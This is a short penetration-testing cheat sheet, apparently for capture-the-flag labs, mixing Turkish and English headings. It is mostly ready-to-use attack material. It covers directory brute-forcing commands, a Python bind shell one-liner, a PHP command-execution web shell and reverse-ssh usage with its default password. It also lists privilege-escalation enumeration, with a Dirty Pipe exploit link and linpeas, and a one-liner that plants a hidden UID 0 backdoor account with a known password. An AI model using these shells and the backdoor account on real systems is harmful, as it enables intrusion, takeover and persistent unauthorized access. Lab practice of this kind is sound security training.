# Reconnianse

## dirscan

```bash
gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://vectorvilla.hv -x php
```

```bash
feroxbuster -u http://officemailcentral.hv -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -u http://officemailcentral.hv/database/FUZZ -e .php,.html,.txt,.json --fs 0 -ic -s
```

## Önemli wordlistler

```
/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```
---

# Exploitation - getting shell

## Reverse Shell

https://www.revshells.com/

## Bind Shell

```bash
python3 -c 'import pty, socket, os; s=socket.socket(); s.bind(("0.0.0.0",51337)); s.listen(1); c, a = s.accept(); os.dup2(c.fileno(),0); os.dup2(c.fileno(),1); os.dup2(c.fileno(),2); pty.spawn("/bin/bash")'
```

## Reverse SSH Static
[Fahrj/reverse-ssh: Statically-linked ssh server with reverse shell functionality](https://github.com/Fahrj/reverse-ssh)

- Running ReverseSSH as bind shell

```
# Victim
victim$ ./reverse-ssh

# Attacker (default password: letmeinbrudipls)
attacker$ ssh -p 31337 <RHOST>
```

## Simple php shell

```bash
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd'] . ' 2>&1');
    }
?>
```

## p0wny php
[p0wp0w](https://github.com/flozz/p0wny-shell/blob/master/shell.php)

---

# Privilage Escalation

[GTFO](https://gtfobins.github.io/)

- Sudo

```bash
sudo -l
```

- SUID Bitleri

```bash
find / -perm -u=s -type f 2>/dev/null
```

- Getcap

```bash
getcap -r / 2>/dev/null
```

- Zamanlı görevler

```bash
crontab -l
```

- Dirty Pipe

[AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits](https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits/tree/main)

- Linpeas

```bash
./linpeas.sh -a > /tmp/linpeas.txt 
less -r /tmp/linpeas.txt #Read with colors
```



---



# Post Privilage Escalation, sustaining easier root

A root user for ssh

```bash
useradd -o -u 0 -g 0 -d /home/test2 -m -s /bin/bash test2 && echo "test2:test2" | chpasswd
```

